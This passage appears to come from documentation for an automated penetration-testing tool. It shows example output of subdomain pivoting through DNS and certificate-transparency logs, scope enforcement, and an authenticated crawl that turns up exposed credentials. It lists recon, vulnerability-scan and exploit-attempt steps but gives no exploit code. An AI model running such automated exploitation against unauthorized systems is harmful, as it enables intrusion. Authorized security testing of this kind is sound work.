  → api.example.com           → 10.0.0.6      (in scope)
  → dev.example.com           → 10.0.0.7      (out of scope - excluded)

[planner] Auto-pivot: discovered subdomain admin.example.com (10.0.0.5)
[planner] Auto-pivot: discovered subdomain api.example.com (10.0.0.6)
[planner] Skipping dev.example.com: out of scope

NEW actions injected into plan:
  [pending] recon: active_recon -> admin.example.com  [after passive_recon_1]
  [pending] recon: active_recon -> api.example.com     [after passive_recon_1]
```

Each pivoted target gets its own full engagement pipeline:
```
admin.example.com:
  → nmap scan → ports open (80, 443, 8080)
  → web tech detect
  → crawl admin.example.com
  → nuclei vuln scan
  → exploit attempt

api.example.com:
  → nmap scan → ports open (443, 3000)
  → web tech detect → Express.js
  → crawl api.example.com
  → nuclei vuln scan
  → exploit attempt
```

**CT Log discovery also triggers pivots:**

```
[recon] Certificate Transparency logs
  → Found subdomains from CT logs:
    • jenkins.hard-target.com     → 203.0.113.50 (IN SCOPE)
    • grafana.hard-target.com     → 203.0.113.50 (IN SCOPE)

[planner] Auto-pivot: CT log subdomain jenkins.hard-target.com
[planner] Auto-pivot: CT log subdomain grafana.hard-target.com
```

**Safety:** Pivoted targets are still checked against the ScopeEnforcer. Out-of-scope targets are silently skipped.

### Combined Example: Full Authenticated Crawl with Scope

```
Command:
  phantom scan staging.internal.com \
    --auth-bearer "eyJhbGciOiJIUzI1NiIs..." \
    --scope-domains "staging.internal.com,api.internal.com" \
    --export-html

What happens:

1. ScopeEnforcer checks: staging.internal.com → ALLOWED
2. AuthManager stores bearer token for staging.internal.com
3. Initial plan generated (7 actions)
4. Passive recon:
   → DNS finds: admin.staging.internal.com (in scope, auto-pivot)
   → DNS finds: staging.internal.com (already in scope)
   → CT logs find: jenkins.internal.com → NOT in scope → blocked by ScopeEnforcer
5. Active recon on staging.internal.com:
   → Ports: 80, 443, 8080, 3000
   → Crawl scheduled for each web port
6. Crawl (unauthenticated) on port 443:
   → 5 pages found (all public)
   → 2 login forms detected!
   → Planner: login forms found → scheduling authenticated crawl
7. Crawl (authenticated):
   → AuthManager provides: Bearer token
   → 42 pages found (37 behind auth!)
   → Critical: /admin/config exposes DB credentials
   → Critical: /api/internal/v2 has no CSRF protection
8. ScopeEnforcer filters all findings:
   → Only findings for staging.internal.com and api.internal.com kept
9. Report generated with all findings + scope summary

Result: 37 authenticated pages (vs 5 unauthenticated),
        8 findings (4 behind auth), 0 out-of-scope violations
```
